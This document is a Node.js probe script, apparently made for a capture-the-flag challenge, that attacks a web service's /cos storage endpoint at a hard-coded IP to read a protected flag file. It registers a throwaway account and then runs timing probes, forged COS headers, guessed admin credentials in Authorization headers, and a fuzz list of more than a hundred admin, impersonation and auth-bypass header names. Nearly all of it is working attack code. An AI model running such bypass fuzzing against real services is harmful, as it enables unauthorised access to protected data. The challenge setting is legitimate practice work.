// probe65: /cos 鉴权机制的精细刻画
const HOST = '110.42.47.164';
const PORT = process.argv[2] || 32042;
const KEY = '/cos/blog-assets-1250000000/flag-part2.txt';

const hit = async (path, headers = {}, method = 'GET') => {
  const t0 = performance.now();
  const r = await fetch(`http://${HOST}:${PORT}${path}`, { method, headers });
  const body = await r.text();
  const ms = performance.now() - t0;
  const sc = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
  return { status: r.status, len: body.length, body, ms, sc, ct: r.headers.get('content-type') };
};

const mkUser = async () => {
  const u = 'p65' + Math.random().toString(36).slice(2, 10);
  const r = await fetch(`http://${HOST}:${PORT}/api/register`, {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: u, password: 'Passw0rd!' }),
  });
  const sc = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
  const m = sc.join(';').match(/sid=([0-9a-f]+)/);
  return { user: u, sid: m ? m[1] : null, status: r.status };
};

(async () => {
  const g = await mkUser();
  console.log(`guest user=${g.user} sid=${g.sid} reg=${g.status}`);

  console.log('\n=== 1) /cos 时序（判断是 map 查表还是内部 HTTP 调用）');
  const t0 = [];
  for (let i = 0; i < 5; i++) t0.push((await hit(KEY)).ms);
  const t1 = [];
  for (let i = 0; i < 5; i++) t1.push((await hit(KEY, { cookie: `sid=${g.sid}` })).ms);
  const t2 = [];
  for (let i = 0; i < 5; i++) t2.push((await hit(KEY, { cookie: 'sid=' + 'a'.repeat(32) })).ms);
  const med = (a) => [...a].sort((x, y) => x - y)[Math.floor(a.length / 2)].toFixed(1);
  console.log(`  无cookie  med=${med(t0)}ms  [${t0.map((x) => x.toFixed(0)).join(',')}]`);
  console.log(`  guest sid med=${med(t1)}ms  [${t1.map((x) => x.toFixed(0)).join(',')}]`);
  console.log(`  bogus sid med=${med(t2)}ms  [${t2.map((x) => x.toFixed(0)).join(',')}]`);

  console.log('\n=== 2) /api/me 是否下发额外 cookie');
  const me = await hit('/api/me', { cookie: `sid=${g.sid}` });
  console.log(`  status=${me.status} body=${me.body.trim()} setCookie=${JSON.stringify(me.sc)}`);

  console.log('\n=== 3) COS 协议内部请求头');
  const cosH = {
    'x-cos-request-id': 'd874adb5b8a09fab',
    'x-cos-hash-crc64ecma': '0',
    'x-cos-security-token': 'admin',
    'x-cos-meta-admin': 'true',
    'x-cos-meta-role': 'admin',
    'x-cos-traffic-limit': '0',
    'x-cos-acl': 'public-read',
    'x-cos-grant-read': 'admin',
    'x-cos-server-side-encryption': 'AES256',
    'x-cos-storage-class': 'STANDARD',
    'x-cos-version-id': 'null',
    'x-cos-request-payer': 'admin',
  };
  for (const [k, v] of Object.entries(cosH)) {
    const r = await hit(KEY, { [k]: v, cookie: `sid=${g.sid}` });
    console.log(`  ${k.padEnd(32)} ${r.status} len=${r.len}${r.status === 200 ? ' <<<< FLAG' : ''}`);
    if (r.status === 200) console.log(r.body);
  }

  console.log('\n=== 4) Authorization 变体');
  const auths = [
    'Basic ' + Buffer.from('admin:').toString('base64'),
    'Basic ' + Buffer.from('admin:admin').toString('base64'),
    'Basic ' + Buffer.from(':' + g.sid).toString('base64'),
    'Bearer ' + g.sid,
    'Bearer admin',
    'Token admin',
    'sid ' + g.sid,
    g.sid,
  ];
  for (const a of auths) {
    const r = await hit(KEY, { authorization: a, cookie: `sid=${g.sid}` });
    console.log(`  ${a.padEnd(42).slice(0, 42)} ${r.status} len=${r.len}${r.status === 200 ? ' <<<< FLAG' : ''}`);
  }

  console.log('\n=== 5) 管理员风格请求头 fuzz（值统一 admin / 1 / true）');
  const names = ['X-Admin','X-Is-Admin','X-IsAdmin','Is-Admin','IsAdmin','Admin','Admin-Only','X-Admin-Only',
    'X-Admin-Token','X-Admin-Key','X-Admin-Secret','X-Admin-Password','X-Admin-User','X-Admin-Name',
    'X-Role','Role','X-User-Role','User-Role','X-Roles','Roles','X-Permission','X-Permissions','Permission',
    'X-Privilege','Privilege','X-Superuser','Superuser','X-Sudo','X-Elevated','X-Trusted','Trusted',
    'X-Authenticated','X-Authenticated-User','X-Auth-User','X-Auth-Role','X-Auth-Scope','X-Auth-Level',
    'X-Forwarded-User','X-Forwarded-Role','X-Forwarded-Groups','X-Forwarded-Email','X-Forwarded-For',
    'X-Real-IP','X-Client-IP','X-Originating-IP','X-Remote-IP','X-Remote-Addr','X-Remote-User',
    'X-Original-User','X-Original-URL','X-Original-URI','X-Rewrite-URL','X-HTTP-Method-Override',
    'X-Session-Id','X-Session','X-Sid','Sid','Session','Session-Id','SessionId','X-Token','Token',
    'X-Access-Token','Access-Token','X-Api-Key','Api-Key','X-Apikey','X-Key','Key','X-Secret','Secret',
    'X-Site-Admin','X-Site-Role','X-Site-Admin-Only','X-Blog-Admin','X-Blog-Owner','X-Owner','Owner',
    'X-Cos-Admin','X-Cos-Role','X-Cos-User','X-Internal','X-Internal-Request','X-Internal-Only',
    'X-Debug','X-Debug-Admin','X-Test','X-Env','X-Impersonate','X-On-Behalf-Of','X-Act-As','X-Assume',
    'X-Impersonate-User','X-Su','X-Sudo-User','X-RunAs','X-Run-As','Impersonate','Act-As',
    'X-Dev','X-Development','X-Staging','X-Bypass','X-Skip-Auth','X-No-Auth','X-Auth-Bypass',
    'X-Trust-Proxy','X-Trusted-Proxy','X-Proxy','X-Gateway','X-Service','X-Service-Name',
    'X-Service-Token','X-Worker','X-Cron','X-Job','X-Queue','X-Message','X-Consumer',
    'X-Blueshark','X-Isctf','X-Platform','X-Ctf','X-Challenge','X-Chal'];
  const vals = ['admin', '1', 'true'];
  let hits = [];
  for (const n of names) {
    for (const v of vals) {
      const r = await hit(KEY, { [n]: v, cookie: `sid=${g.sid}` });
      if (r.status !== 403) hits.push(`${n}: ${v} -> ${r.status} len=${r.len}`);
      if (r.status === 200) { console.log(`\n%%%% FLAG via ${n}: ${v} %%%%\n${r.body}\n`); process.exit(0); }
    }
  }
  console.log(`  测试 ${names.length * vals.length} 组，非 403 的: ${hits.length ? '\n    ' + hits.join('\n    ') : '无'}`);

  console.log('\n=== 6) method 变体 + body');
  for (const m of ['GET', 'PUT', 'HEAD', 'OPTIONS', 'TRACE']) {
    const r = await hit(KEY, { cookie: `sid=${g.sid}`, 'content-type': 'application/json' }, m);
    console.log(`  ${m.padEnd(8)} ${r.status} len=${r.len} ct=${r.ct}`);
  }
})();
